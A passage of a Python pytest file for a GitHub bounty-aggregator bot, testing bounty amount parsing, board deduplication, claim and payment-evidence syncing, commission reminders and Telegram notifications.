import importlib
import json
import sys
from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest
import requests

BOT_USER = {"login": "github-actions[bot]"}

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))


@pytest.fixture(autouse=True)
def env(monkeypatch):
    monkeypatch.setenv("GITHUB_TOKEN", "test-token")
    monkeypatch.setenv("BOARD_REPO", "owner/board")
    monkeypatch.chdir(ROOT)
    yield


@pytest.fixture()
def bot(env):
    import bot as bot_module

    importlib.reload(bot_module)
    return bot_module


def test_parse_amount_variants(bot):
    assert bot.parse_amount("Fix bug [Bounty $3000]") == 3000
    assert bot.parse_amount("1,500 USD reward") == 1500
    assert bot.parse_amount("💎 500") == 500
    assert bot.parse_amount("200 €") == 200
    assert bot.parse_amount("no amount here") == 0


def test_parse_amount_k_suffix(bot):
    assert bot.parse_amount("[Bounty $5k] Multicore FP32") == 5000
    assert bot.parse_amount("$2.5k reward") == 2500


def test_parse_amount_usdc(bot):
    assert bot.parse_amount("Bounty 50 USDC") == 50
    assert bot.parse_amount("reward: 1,200 USDC") == 1200
    assert bot.parse_amount("prix 200USDC") == 200
    # le retour à la ligne avant USDC ne doit pas coller un entier isolé au montant
    assert bot.parse_amount("balance 12345\nUSDC Pendulum") == 0


def test_is_fresh_skips_closed_and_old(bot):
    now = datetime.now(timezone.utc)
    assert bot.is_fresh({"state": "open", "created_at": now.isoformat()}) is True
    old = (now - timedelta(days=bot.MAX_AGE_DAYS + 1)).isoformat()
    assert bot.is_fresh({"state": "open", "created_at": old}) is False
    assert bot.is_fresh({"state": "closed", "created_at": now.isoformat()}) is False


def test_is_mirror_detects_board_links(bot):
    assert bot.is_mirror({"body": "Source URL https://github.com/owner/board/issues/22"}) is True
    assert bot.is_mirror({"body": "https://github.com/a/b/issues/1"}) is False


def test_is_mirror_detects_other_board_template(bot):
    body = "Bounty: $100" + chr(10) + "Link: https://github.com/a/b/issues/7" + chr(10) + chr(10) + "---" + chr(10)
    body += "Comment `/claim` on this issue to claim it."
    assert bot.is_mirror({"body": body}) is True


def test_main_skips_stale_and_mirror_issues(bot, tmp_path, monkeypatch):
    monkeypatch.setattr(bot, "SEEN_FILE", tmp_path / "seen.json")
    monkeypatch.setattr(bot, "REPOS_FILE", tmp_path / "repos.json")
    bot.save(bot.SEEN_FILE, {})
    bot.save(bot.REPOS_FILE, {"a/b": "Python"})
    now = datetime.now(timezone.utc)
    issues = [
        {  # périmée (au-delà du seuil max_age_days)
            "id": 1,
            "repository_url": "https://api.github.com/repos/a/b",
            "html_url": "https://github.com/a/b/issues/1",
            "title": "[Bounty $900] old",
            "body": "",
            "labels": [],
            "comments": 0,
            "state": "open",
            "created_at": (now - timedelta(days=bot.MAX_AGE_DAYS + 1)).isoformat(),
            "number": 1,
        },
        {  # miroir de notre board
            "id": 2,
            "repository_url": "https://api.github.com/repos/a/b",
            "html_url": "https://github.com/a/b/issues/2",
            "title": "[Bounty $900] mirror",
            "body": "Source: https://github.com/owner/board/issues/22",
            "labels": [],
            "comments": 0,
            "state": "open",
            "created_at": now.isoformat(),
            "number": 2,
        },
    ]
    monkeypatch.setattr(bot, "search_bounties", lambda: issues)
    monkeypatch.setattr(bot, "ensure_labels", lambda: 0)
    monkeypatch.setattr(bot, "dedupe_board", lambda s: 0)
    monkeypatch.setattr(bot, "close_rejected", lambda s: 0)
    monkeypatch.setattr(bot, "tidy_closed_labels", lambda s: 0)
    monkeypatch.setattr(bot, "reopen_unsettled", lambda s: 0)
    monkeypatch.setattr(bot, "sync_claimed", lambda s: 0)
    monkeypatch.setattr(bot, "sync_commissions", lambda s: 0)
    monkeypatch.setattr(bot, "withdraw_pending_claims", lambda s: 0)
    monkeypatch.setattr(bot, "sync_notifications", lambda s: 0)
    monkeypatch.setattr(bot, "warn_token_expiry", lambda s: 0)
    monkeypatch.setattr(bot, "notify_pending", lambda s: 0)
    created = []
    monkeypatch.setattr(bot, "create_board_issue", lambda i, a, lang, s: created.append(i["id"]) or 42)

    bot.main()

    assert created == []


def test_score_fresh_vs_old(bot):
    now = datetime.now(timezone.utc)
    fresh = bot.score(1000, 0, now.isoformat())
    old = bot.score(1000, 0, (now - timedelta(days=10)).isoformat())
    assert fresh == pytest.approx(2000, rel=0.05)
    assert old == 1000.0
    assert bot.score(1000, 3, (now - timedelta(days=10)).isoformat()) == 250.0


def test_main_skips_board_and_seen_and_publishes_new(bot, tmp_path, monkeypatch):
    monkeypatch.setitem(bot.CFG, "telegram_new_bounties", True)
    seen = {
        "111": {
            "board": 1,
            "amount": 500,
            "lang": "Python",
            "score": 500,
            "url": "https://github.com/a/b/issues/1",
            "at": "x",
        }
    }
    monkeypatch.setattr(bot, "SEEN_FILE", tmp_path / "seen.json")
    monkeypatch.setattr(bot, "REPOS_FILE", tmp_path / "repos.json")
    bot.save(bot.SEEN_FILE, seen)
    bot.save(bot.REPOS_FILE, {"a/b": "Python"})

    issues = [
        {  # déjà vu
            "id": 111,
            "repository_url": "https://api.github.com/repos/a/b",
            "html_url": "https://github.com/a/b/issues/1",
            "title": "x",
            "body": "",
            "labels": [],
            "comments": 0,
            "created_at": "2026-12-16T00:00:00Z",
            "number": 1,
        },
        {  # issue du board : ne doit jamais être republiée
            "id": 222,
            "repository_url": "https://api.github.com/repos/owner/board",
            "html_url": "https://github.com/owner/board/issues/5",
            "title": "[BOUNTY $500] a/b#2",
            "body": "",
            "labels": [{"name": "bounty"}],
            "comments": 0,
            "created_at": "2026-12-16T00:00:00Z",
            "number": 5,
        },
        {  # nouvelle prime
            "id": 333,
            "repository_url": "https://api.github.com/repos/a/b",
            "html_url": "https://github.com/a/b/issues/3",
            "title": "Fix [Bounty $800]",
            "body": "",
            "labels": [],
            "comments": 0,
            "created_at": "2026-12-16T00:00:00Z",
            "number": 3,
        },
    ]
    monkeypatch.setattr(bot, "search_bounties", lambda: issues)
    monkeypatch.setattr(bot, "ensure_labels", lambda: 0)
    monkeypatch.setattr(bot, "dedupe_board", lambda s: 0)
    monkeypatch.setattr(bot, "close_rejected", lambda s: 0)
    monkeypatch.setattr(bot, "tidy_closed_labels", lambda s: 0)
    monkeypatch.setattr(bot, "reopen_unsettled", lambda s: 0)
    monkeypatch.setattr(bot, "sync_claimed", lambda s: 0)
    monkeypatch.setattr(bot, "sync_commissions", lambda s: 0)
    monkeypatch.setattr(bot, "withdraw_pending_claims", lambda s: 0)
    monkeypatch.setattr(bot, "sync_notifications", lambda s: 0)
    monkeypatch.setattr(bot, "warn_token_expiry", lambda s: 0)
    monkeypatch.setattr(
        bot,
        "gh_get",
        lambda url, params=None: {"language": "Python", "stargazers_count": 0, "pushed_at": None},
    )
    created = []
    monkeypatch.setattr(
        bot, "create_board_issue", lambda i, a, lang, s: created.append((i["id"], a, lang, s)) or 42
    )
    posted = []
    monkeypatch.setattr(bot, "telegram_post", lambda i, a, lang, s, n: posted.append(n))

    bot.main()

    assert [c[0] for c in created] == [333]
    assert created[0][1] == 800
    assert posted == [42]
    saved = json.loads(bot.SEEN_FILE.read_text())
    assert "333" in saved and saved["333"]["board"] == 42


def test_dedupe_board_closes_duplicate_and_realigns_seen(bot, monkeypatch):
    seen = {
        "444": {
            "board": 35,
            "amount": 3000,
            "lang": "Python",
            "score": 6531.3,
            "url": "https://github.com/a/b/issues/44",
            "at": "x",
        }
    }
    board_issues = [
        {"number": 34, "title": "[BOUNTY $3000] a/b#44", "body": "**Lien :** https://github.com/a/b/issues/44"},
        {"number": 35, "title": "[BOUNTY $3000] a/b#44", "body": "**Lien :** https://github.com/a/b/issues/44"},
        {"number": 36, "title": "[BOUNTY $925] a/b#45", "body": "**Lien :** https://github.com/a/b/issues/45"},
    ]
    monkeypatch.setattr(bot, "gh_get", lambda url, params=None: board_issues)
    calls = []
    monkeypatch.setattr(bot, "gh_post", lambda url, payload: calls.append(("POST", url, payload)))
    monkeypatch.setattr(bot, "gh_patch", lambda url, payload: calls.append(("PATCH", url, payload)))

    assert bot.dedupe_board(seen) == 1
    assert seen["444"]["board"] == 35
    patched = [c for c in calls if c[0] == "PATCH"]
    assert patched == [("PATCH", f"{bot.API}/repos/{bot.BOARD_REPO}/issues/34", {"state": "closed"})]
    comment = [c[2]["body"] for c in calls if c[0] == "POST"][0]
    assert "Duplicate of #35" in comment


def test_reopen_unsettled_reopens_claimed_with_open_source(bot, monkeypatch):
    board_issues = [
        {"number": 4, "body": "**Lien :** https://github.com/a/b/issues/8", "labels": [{"name": "claimed"}]},
        {"number": 9, "body": "**Lien :** https://github.com/a/b/issues/9", "labels": [{"name": "claimed"}]},
        {
            "number": 10,
            "body": "**Lien :** https://github.com/a/b/issues/10",
            "labels": [{"name": "claimed"}, {"name": "solved"}],
        },
    ]

    def fake_gh_get(url, params=None):
        if url.endswith("/issues"):
            return board_issues
        if url.endswith("/repos/a/b/issues/8"):
            return {"state": "open"}
        if url.endswith("/repos/a/b/issues/9"):
            return {"state": "closed"}
        raise AssertionError(url)

    monkeypatch.setattr(bot, "gh_get", fake_gh_get)
    patched = []
    monkeypatch.setattr(bot, "gh_patch", lambda url, payload: patched.append((url, payload)))

    assert bot.reopen_unsettled() == 1
    assert patched == [(f"{bot.API}/repos/{bot.BOARD_REPO}/issues/4", {"state": "open"})]


def test_reopen_unsettled_tolere_un_refus_http(bot, monkeypatch):
    board_issues = [
        {"number": 4, "body": "**Lien :** https://github.com/a/b/issues/8", "labels": [{"name": "claimed"}]},
        {"number": 5, "body": "**Lien :** https://github.com/a/b/issues/9", "labels": [{"name": "claimed"}]},
    ]

    def fake_gh_get(url, params=None):
        if url.endswith("/issues"):
            return board_issues
        return {"state": "open"}

    def fake_gh_patch(url, payload):
        if url.endswith("/issues/4"):
            raise requests.HTTPError("403 Forbidden")

    monkeypatch.setattr(bot, "gh_get", fake_gh_get)
    monkeypatch.setattr(bot, "gh_patch", fake_gh_patch)

    assert bot.reopen_unsettled() == 1


def test_sync_claimed_marks_solved(bot, monkeypatch):
    seen = {
        "333": {
            "board": 42,
            "amount": 800,
            "lang": "Python",
            "score": 800,
            "url": "https://github.com/a/b/issues/3",
            "at": "x",
        }
    }
    calls = []

    def fake_gh_get(url, params=None):
        if url.endswith("/issues") and params and params.get("labels") == "claimed":
            return [
                {
                    "number": 42,
                    "body": "**Lien :** https://github.com/a/b/issues/3",
                    "labels": [{"name": "claimed"}],
                }
            ]
        if url.endswith("/issues") and params and params.get("state") == "open":
            return []
        if url.endswith("/repos/a/b/issues/3"):
            return {"state": "closed"}
        if url.endswith("/repos/a/b/issues/3/comments"):
            return [
                {
                    "body": "Bounty paid ✅ tx 0xabc123def456",
                    "html_url": "https://github.com/a/b/issues/3#issuecomment-1",
                }
            ]
        raise AssertionError(url)

    monkeypatch.setattr(bot, "gh_get", fake_gh_get)

    class Resp:
        ok = True
        status_code = 204

        def raise_for_status(self):
            pass

    def fake_post(url, headers=None, json=None, timeout=None):
        calls.append(("POST", url, json))
        return Resp()

    def fake_patch(url, headers=None, json=None, timeout=None):
        calls.append(("PATCH", url, json))
        return Resp()

    def fake_delete(url, headers=None, json=None, timeout=None):
        calls.append(("DELETE", url, json))
        return Resp()

    monkeypatch.setattr(bot.requests, "post", fake_post)
    monkeypatch.setattr(bot.requests, "patch", fake_patch)
    monkeypatch.setattr(bot.requests, "delete", fake_delete)

    assert bot.sync_claimed(seen) == 1
    assert seen["333"]["solved"] is True
    assert seen["333"]["paid"] is True
    assert seen["333"]["commission"] == 80.0
    assert any(c[0] == "PATCH" and c[2] == {"state": "closed"} for c in calls)
    comment = [c[2]["body"] for c in calls if c[0] == "POST" and c[1].endswith("/comments")][0]
    assert "payment confirmed" in comment


def test_sync_claimed_flags_missing_payment_evidence(bot, monkeypatch):
    seen = {
        "333": {
            "board": 42,
            "amount": 800,
            "lang": "Python",
            "score": 800,
            "url": "https://github.com/a/b/issues/3",
            "at": "x",
        }
    }
    calls = []

    def fake_gh_get(url, params=None):
        if url.endswith("/issues") and params and params.get("labels") == "claimed":
            return [
                {
                    "number": 42,
                    "body": "**Lien :** https://github.com/a/b/issues/3",
                    "labels": [{"name": "claimed"}],
                }
            ]
        if url.endswith("/issues") and params and params.get("state") == "open":
            return []
        if url.endswith("/repos/a/b/issues/3"):
            return {"state": "closed"}
        if url.endswith("/repos/a/b/issues/3/comments"):
            return [{"body": "Thanks, closing.", "html_url": "https://github.com/a/b/issues/3#issuecomment-2"}]
        raise AssertionError(url)

    monkeypatch.setattr(bot, "gh_get", fake_gh_get)

    class Resp:
        ok = True
        status_code = 204

        def raise_for_status(self):
            pass

    def fake_post(url, headers=None, json=None, timeout=None):
        calls.append(("POST", url, json))
        return Resp()

    def fake_patch(url, headers=None, json=None, timeout=None):
        calls.append(("PATCH", url, json))
        return Resp()

    def fake_delete(url, headers=None, json=None, timeout=None):
        calls.append(("DELETE", url, json))
        return Resp()

    monkeypatch.setattr(bot.requests, "post", fake_post)
    monkeypatch.setattr(bot.requests, "patch", fake_patch)
    monkeypatch.setattr(bot.requests, "delete", fake_delete)

    assert bot.sync_claimed(seen) == 1
    assert seen["333"]["paid"] is False
    comment = [c[2]["body"] for c in calls if c[0] == "POST" and c[1].endswith("/comments")][0]
    assert "no payment proof found" in comment


def test_payment_evidence_ignore_les_commentaires_de_tiers(bot):
    """tt-metal#69121 : la prose d'un inconnu qui dit « payout » n'est pas une preuve de paiement."""
    comments = [
        {
            "body": "## Technical Proposal — Tracked payout: $5,000",
            "html_url": "https://github.com/a/b/issues/3#issuecomment-1",
            "author_association": "NONE",
        },
        {
            "body": "paid ✅",
            "html_url": "https://github.com/a/b/issues/3#issuecomment-2",
            "author_association": "FIRST_TIMER",
        },
        {
            "body": "I've initiated the payment process via email.",
            "html_url": "https://github.com/a/b/issues/3#issuecomment-3",
            "author_association": "CONTRIBUTOR",
        },
    ]
    assert bot.payment_evidence(comments) == "https://github.com/a/b/issues/3#issuecomment-3"
    assert bot.payment_evidence(comments[:2]) is None


def test_sync_claimed_closes_unclaimed_board_issue(bot, monkeypatch):
    seen = {
        "333": {
            "board": 40,
            "amount": 750,
            "lang": "Python",
            "score": 750,
            "url": "https://github.com/a/b/issues/3",
            "at": "x",
        }
    }
    calls = []

    def fake_gh_get(url, params=None):
        if url.endswith("/issues") and params and params.get("labels") == "claimed":
            return []
        if url.endswith("/issues") and params and params.get("state") == "open":
            return [
                {
                    "number": 40,
                    "title": "[BOUNTY $750] a/b#3",
                    "body": "**Lien :** https://github.com/a/b/issues/3",
                    "labels": [{"name": "bounty"}, {"name": "open"}],
                }
            ]
        if url.endswith("/repos/a/b/issues/3"):
            return {"state": "closed"}
        if url.endswith("/repos/a/b/issues/3/comments"):
            return []
        raise AssertionError(url)

    monkeypatch.setattr(bot, "gh_get", fake_gh_get)

    class Resp:
        ok = True
        status_code = 204

        def raise_for_status(self):
            pass

    def fake_post(url, headers=None, json=None, timeout=None):
        calls.append(("POST", url, json))
        return Resp()

    def fake_patch(url, headers=None, json=None, timeout=None):
        calls.append(("PATCH", url, json))
        return Resp()

    def fake_delete(url, headers=None, json=None, timeout=None):
        calls.append(("DELETE", url, json))
        return Resp()

    monkeypatch.setattr(bot.requests, "post", fake_post)
    monkeypatch.setattr(bot.requests, "patch", fake_patch)
    monkeypatch.setattr(bot.requests, "delete", fake_delete)

    assert bot.sync_claimed(seen) == 1
    assert seen["333"]["solved"] is True
    assert "commission" not in seen["333"]
    comment = [c[2]["body"] for c in calls if c[0] == "POST" and c[1].endswith("/comments")][0]
    assert "No claim" in comment
    assert any(c[0] == "PATCH" and c[2] == {"state": "closed"} for c in calls)
    assert any(c[0] == "DELETE" and c[1].endswith("/labels/open") for c in calls)


def test_notify_pending_posts_unannounced_once(bot, monkeypatch):
    monkeypatch.setitem(bot.CFG, "telegram_new_bounties", True)
    monkeypatch.setattr(bot, "TELEGRAM_TOKEN", "123:abc")
    monkeypatch.setattr(bot, "TELEGRAM_CHAT_ID", "42")
    seen = {
        "1": {
            "board": 1,
            "amount": 500,
            "lang": "Python",
            "score": 500,
            "url": "https://github.com/a/b/issues/1",
            "notified": True,
        },
        "2": {
            "board": 2,
            "amount": 800,
            "lang": "Python",
            "score": 800,
            "url": "https://github.com/a/b/issues/2",
        },
    }
    monkeypatch.setattr(
        bot,
        "gh_get",
        lambda url, params=None: {
            "title": "Fix [Bounty $800]",
            "html_url": url.replace("https://api.github.com/repos/", "https://github.com/"),
        },
    )
    posted = []
    monkeypatch.setattr(bot, "telegram_post", lambda i, a, lang, s, n: posted.append((n, a)))
    monkeypatch.setattr(bot.time, "sleep", lambda s: None)

    assert bot.notify_pending(seen) == 1
    assert posted == [(2, 800.0)]
    assert seen["2"]["notified"] is True
    assert bot.notify_pending(seen) == 0


def test_notify_pending_noop_without_webhook(bot, monkeypatch):
    monkeypatch.setattr(bot, "TELEGRAM_TOKEN", "")
    monkeypatch.setattr(bot, "TELEGRAM_CHAT_ID", "")
    seen = {"2": {"board": 2, "amount": 800, "lang": "Python", "score": 800, "url": "https://github.com/a/b/issues/2"}}
    assert bot.notify_pending(seen) == 0
    assert "notified" not in seen["2"]


def test_payment_instructions_list_only_configured_methods():
    import payments

    block = payments.instructions(300, {"binance_uid": "747986613", "paypal": "paypal.me/ghilexx"})
    assert "$300" in block
    assert "Binance UID: `747986613`" in block
    assert "paypal.me/ghilexx" in block
    assert "USDT" not in block
    assert "NOWPayments" not in block


def test_payment_instructions_without_paypal():
    import payments

    block = payments.instructions(300, {"binance_uid": "747986613", "paypal": ""})
    assert "Binance UID" in block
    assert "PayPal" not in block


def test_payment_reference_detects_binance_and_paypal():
    import payments

    assert payments.payment_reference("Binance order ID 1234567890") == "1234567890"
    assert payments.payment_reference("paypal transaction 8AB12345CD678901E") == "8AB12345CD678901E"
    assert payments.payment_reference("rien ici") is None


def test_instruction_text_is_not_a_payment_reference():
    import payments

    body = payments.instructions(300, {"binance_uid": "747986613"})
    assert payments.is_instruction(body) is True
    assert payments.payment_reference(body) is None


def test_load_config_merges_private_payments_only_whitelisted(monkeypatch, tmp_path):
    import payments

    cfg = tmp_path / "config.json"
    priv = tmp_path / "payments-private.json"
    cfg.write_text('{"commission_rate": 0.1}')
    priv.write_text(
        '{"_note": "x", "binance_uid": "123123123", "paypal": "paypal.me/priv", "usdt_bep20": "0xdead"}'
    )
    monkeypatch.setattr(payments, "CONFIG_FILE", cfg)
    monkeypatch.setattr(payments, "PRIVATE_FILE", priv)

    loaded = payments.load_config()
    assert loaded["binance_uid"] == "123123123"
    assert loaded["paypal"] == "paypal.me/priv"
    assert loaded["commission_rate"] == 0.1
    assert "usdt_bep20" not in loaded
    block = payments.instructions(100)
    assert "123123123" in block
    assert "0xdead" not in block
    assert "USDT" not in block


def test_load_config_public_keys_win_and_missing_private_is_ok(monkeypatch, tmp_path):
    import payments

    cfg = tmp_path / "config.json"
    cfg.write_text('{"binance_uid": "555555555"}')
    monkeypatch.setattr(payments, "CONFIG_FILE", cfg)
    monkeypatch.setattr(payments, "PRIVATE_FILE", tmp_path / "absent.json")

    assert payments.load_config()["binance_uid"] == "555555555"
    assert payments.methods() == [("binance", "Binance UID: `555555555`")]


def test_sync_commissions_marks_paid_on_confirmation(bot, monkeypatch):
    comments = [
        {"body": "✅ **@dev1** claimed this bounty (PR #16).", "user": BOT_USER, "created_at": "2026-12-16T00:00:00Z"},
        {"body": "Binance order ID 1234567890", "created_at": "2026-12-16T01:00:00Z"},
        {"body": "/paid", "user": {"login": "owner"}, "created_at": "2026-12-16T02:00:00Z"},
    ]
    monkeypatch.setattr(bot, "gh_get", lambda url, params=None: comments)
    posted = []
    monkeypatch.setattr(bot, "gh_post", lambda url, payload: posted.append(payload))
    seen = {"1": {"board": 42, "amount": 3000}}

    assert bot.sync_commissions(seen) == 1
    entry = seen["1"]
    assert entry["commission_status"] == "verified"
    assert entry["commission"] == 300.0
    assert entry["commission_dev"] == "dev1"
    assert entry["commission_ref"] == "1234567890"
    assert any("confirmed" in p["body"] for p in posted)
    assert bot.sync_commissions(seen) == 0


def test_sync_commissions_ignores_paid_by_third_party(bot, monkeypatch):
    comments = [
        {"body": "✅ **@dev1** claimed this bounty (PR #16).", "user": BOT_USER, "created_at": "2026-12-16T00:00:00Z"},
        {"body": "Binance order ID 1234567890", "created_at": "2026-12-16T01:00:00Z"},
        {"body": "/paid", "user": {"login": "mallory"}, "created_at": "2026-12-16T02:00:00Z"},
    ]
    monkeypatch.setattr(bot, "gh_get", lambda url, params=None: comments)
    monkeypatch.setattr(bot, "gh_post", lambda url, payload: None)
    seen = {"1": {"board": 42, "amount": 3000}}

    bot.sync_commissions(seen)
    assert seen["1"]["commission_status"] != "verified"


def test_sync_commissions_reminds_with_binance_uid(bot, monkeypatch, pay_config):
    old = (datetime.now(timezone.utc) - timedelta(hours=30)).isoformat()
    comments = [{"body": "✅ **@dev1** claimed this bounty (PR #16).", "user": BOT_USER, "created_at": old}]
    monkeypatch.setattr(bot, "gh_get", lambda url, params=None: comments)
    posted = []
    monkeypatch.setattr(bot, "gh_post", lambda url, payload: posted.append(payload))
    seen = {"1": {"board": 42, "amount": 3000}}

    assert bot.sync_commissions(seen) == 1
    assert seen["1"]["commission_status"] == "due"
    assert "@dev1 reminder" in posted[0]["body"]
    assert "Binance UID" in posted[0]["body"]
    assert pay_config["binance_uid"] in posted[0]["body"]
    assert "USDT" not in posted[0]["body"]
    assert bot.sync_commissions(seen) == 0


def test_sync_commissions_no_reminder_before_24h(bot, monkeypatch):
    recent = datetime.now(timezone.utc).isoformat()
    comments = [{"body": "✅ **@dev1** claimed this bounty (PR #16).", "user": BOT_USER, "created_at": recent}]
    monkeypatch.setattr(bot, "gh_get", lambda url, params=None: comments)
    posted = []
    monkeypatch.setattr(bot, "gh_post", lambda url, payload: posted.append(payload))
    seen = {"1": {"board": 42, "amount": 3000}}

    assert bot.sync_commissions(seen) == 0
    assert seen["1"]["commission_status"] == "due"
    assert posted == []


def test_trust_factor_prefers_active_popular_repo(bot):
    recent = datetime.now(timezone.utc).isoformat()
    old = (datetime.now(timezone.utc) - timedelta(days=400)).isoformat()
    assert bot.trust_factor({"stars": 500, "pushed_at": recent}) == 1.2
    assert bot.trust_factor({"stars": 0, "pushed_at": old}) == 0.8
    assert bot.trust_factor({"stars": 0, "pushed_at": None}) == 1.0


def test_trust_factor_halves_repo_with_no_merged_pr(bot):
    """Dépôt sans une seule PR mergée (ferme à primes) : score divisé par deux."""
    recent = datetime.now(timezone.utc).isoformat()
    assert bot.trust_factor({"stars": 0, "pushed_at": None, "merged_prs": 0}) == 0.5
    assert bot.trust_factor({"stars": 500, "pushed_at": recent, "merged_prs": 0}) == 0.6
    assert bot.trust_factor({"stars": 0, "pushed_at": None, "merged_prs": 1}) == 1.0
    assert bot.trust_factor({"stars": 0, "pushed_at": None, "merged_prs": None}) == 1.0


def test_repo_info_counts_merged_prs_once_and_caches(bot, monkeypatch):
    calls = []

    def fake_get(url, params=None):
        calls.append(url)
        if url.endswith("/repos/a/b"):
            return {"language": "Python", "stargazers_count": 3, "pushed_at": None}
        if url.endswith("/search/issues"):
            assert params["q"] == "repo:a/b is:pr is:merged"
            return {"total_count": 0}
        raise AssertionError(url)

    monkeypatch.setattr(bot, "gh_get", fake_get)
    cache = {}
    info = bot.repo_info("a/b", cache)
    assert info["merged_prs"] == 0
    assert cache["a/b"]["merged_prs"] == 0
    n = len(calls)
    assert bot.repo_info("a/b", cache)["merged_prs"] == 0
    assert len(calls) == n  # deuxième passage servi par le cache


def test_repo_info_backfills_merged_prs_for_old_cache_entries(bot, monkeypatch):
    monkeypatch.setattr(bot, "gh_get", lambda url, params=None: {"total_count": 12})
    cache = {"a/b": {"lang": "Python", "stars": 5, "pushed_at": None}}
    info = bot.repo_info("a/b", cache)
    assert info["merged_prs"] == 12
    assert cache["a/b"]["merged_prs"] == 12


def test_dedupe_board_resolves_listing_from_other_board(bot, monkeypatch):
    seen = {
        "444": {"board": 39, "url": "https://github.com/a/b/issues/44", "amount": 100},
        "555": {"board": 43, "url": "https://github.com/x/floky-board/issues/36", "amount": 100},
    }
    board_issues = [
        {"number": 39, "title": "[BOUNTY $100] a/b#44", "body": "Link: https://github.com/a/b/issues/44"},
        {
            "number": 43,
            "title": "[BOUNTY $100] x/floky-board#36",
            "body": "Link: https://github.com/x/floky-board/issues/36",
        },
    ]
    listing_body = "Link: https://github.com/a/b/issues/44" + chr(10) + chr(10) + "---" + chr(10)
    listing_body += "Comment `/claim` on this issue to claim it."
    listing = {"body": listing_body}

    def fake_get(url, params=None):
        if url.endswith("/issues"):
            return board_issues
        return listing

    monkeypatch.setattr(bot, "gh_get", fake_get)
    calls = []
    monkeypatch.setattr(bot, "gh_post", lambda url, payload: calls.append(("POST", url, payload)))
    monkeypatch.setattr(bot, "gh_patch", lambda url, payload: calls.append(("PATCH", url, payload)))

    assert bot.dedupe_board(seen) == 1
    assert seen["555"]["board"] == 39
    assert [c[1] for c in calls if c[0] == "PATCH"] == [f"{bot.API}/repos/{bot.BOARD_REPO}/issues/43"]


def test_config_couvre_les_requetes_radar(bot):
    """La veille continue doit couvrir les requêtes de bounty-radar (labels + titre large)."""
    queries = " | ".join(bot.CFG["queries"]).lower()
    assert "label:bounty" in queries
    assert "💎 bounty" in queries
    assert '"bounty" in:title' in queries


def test_is_mirror_detects_listing_title(bot):
    assert bot.is_mirror({"title": "[BOUNTY $925] zhangjiayang6835-cyber/bounty-plaza#4477 — [Bounty] x"}) is True
    assert bot.is_mirror({"title": "[bounty] lsp-hover-signatures"}) is False


def test_is_question_skips_question_issues(bot):
    # vjeux/slean#47 : « Question: can the soundness bounty be paid in USDC? » — une question, pas une prime
    assert bot.is_question({"title": "Question: can the soundness bounty be paid in USDC?"}) is True
    assert bot.is_question({"title": "[Question] how does the reward work"}) is True
    assert bot.is_question({"title": "Fix parser crash [Bounty $200]"}) is False
    assert bot.is_question({"title": "[BOUNTY $50] Add docs"}) is False


def test_main_silencieux_sans_drapeau_telegram(bot, tmp_path, monkeypatch):
    monkeypatch.setitem(bot.CFG, "telegram_new_bounties", False)
    monkeypatch.setattr(bot, "SEEN_FILE", tmp_path / "seen.json")
    monkeypatch.setattr(bot, "REPOS_FILE", tmp_path / "repos.json")
    bot.save(bot.SEEN_FILE, {})
    bot.save(bot.REPOS_FILE, {"a/b": "Python"})
    issues = [
        {
            "id": 333,
            "repository_url": "https://api.github.com/repos/a/b",
            "html_url": "https://github.com/a/b/issues/3",
            "title": "Fix [Bounty $800]",
            "body": "",
            "labels": [],
            "comments": 0,
            "created_at": "2026-12-16T00:00:00Z",
            "number": 3,
        }
    ]
    monkeypatch.setattr(bot, "search_bounties", lambda: issues)
    monkeypatch.setattr(bot, "ensure_labels", lambda: 0)
    monkeypatch.setattr(bot, "dedupe_board", lambda s: 0)
    monkeypatch.setattr(bot, "close_rejected", lambda s: 0)
    monkeypatch.setattr(bot, "tidy_closed_labels", lambda s: 0)
    monkeypatch.setattr(bot, "reopen_unsettled", lambda s: 0)
    monkeypatch.setattr(bot, "sync_claimed", lambda s: 0)
    monkeypatch.setattr(bot, "sync_commissions", lambda s: 0)
    monkeypatch.setattr(bot, "withdraw_pending_claims", lambda s: 0)
    monkeypatch.setattr(bot, "sync_notifications", lambda s: 0)
    monkeypatch.setattr(bot, "warn_token_expiry", lambda s: 0)
    monkeypatch.setattr(
        bot,
        "gh_get",
        lambda url, params=None: {"language": "Python", "stargazers_count": 0, "pushed_at": None},
    )
    monkeypatch.setattr(bot, "create_board_issue", lambda i, a, lang, s: 42)
    posted = []
    monkeypatch.setattr(bot, "telegram_post", lambda i, a, lang, s, n: posted.append(n))

    bot.main()

    assert posted == []
    saved = json.loads(bot.SEEN_FILE.read_text())
    assert saved["333"]["notified"] is True


def test_notify_pending_desactive_par_defaut(bot, monkeypatch):
    monkeypatch.setitem(bot.CFG, "telegram_new_bounties", False)
    monkeypatch.setattr(bot, "TELEGRAM_TOKEN", "123:abc")
    monkeypatch.setattr(bot, "TELEGRAM_CHAT_ID", "42")
    seen = {"2": {"board": 2, "amount": 800, "lang": "Python", "score": 800, "url": "https://github.com/a/b/issues/2"}}
    assert bot.notify_pending(seen) == 0
    assert "notified" not in seen["2"]


def test_notify_ask_et_poll(tmp_path, monkeypatch):
    import notify

    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr(notify, "DECISIONS_FILE", tmp_path / "decisions.json")
    monkeypatch.setattr(notify, "OFFSET_FILE", tmp_path / "offset.json")
    monkeypatch.setattr(notify, "ENV_FILE", tmp_path / "none.env")
    monkeypatch.setenv("TELEGRAM_BOT_TOKEN", "123:abc")
    monkeypatch.setenv("TELEGRAM_CHAT_ID", "42")
    sent = []
    updates = {"result": []}

    def fake_post(url, json=None, timeout=None):
        sent.append((url, json))

        class Resp:
            def json(self):
                return {"ok": True, "result": updates["result"]}

        return Resp()

    monkeypatch.setattr(notify.requests, "post", fake_post)

    did = notify.ask("Choisir ?", ["Oui", "Non"])
    assert sent[0][0].endswith("/sendMessage")
    assert sent[0][1]["reply_markup"]["inline_keyboard"][0][0]["callback_data"] == f"dec:{did}:0"
    assert notify._load_decisions()[did]["status"] == "pending"

    updates["result"] = [
        {
            "update_id": 10,
            "callback_query": {"id": "cb1", "data": f"dec:{did}:1", "message": {"chat": {"id": 42}}},
        }
    ]
    assert notify.poll() == [did]
    decisions = notify._load_decisions()
    assert decisions[did]["choice"] == "Non"
    assert decisions[did]["status"] == "resolved"
    assert json.loads((tmp_path / "offset.json").read_text())["offset"] == 11


def test_notify_poll_reponse_texte(tmp_path, monkeypatch):
    import notify

    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr(notify, "DECISIONS_FILE", tmp_path / "decisions.json")
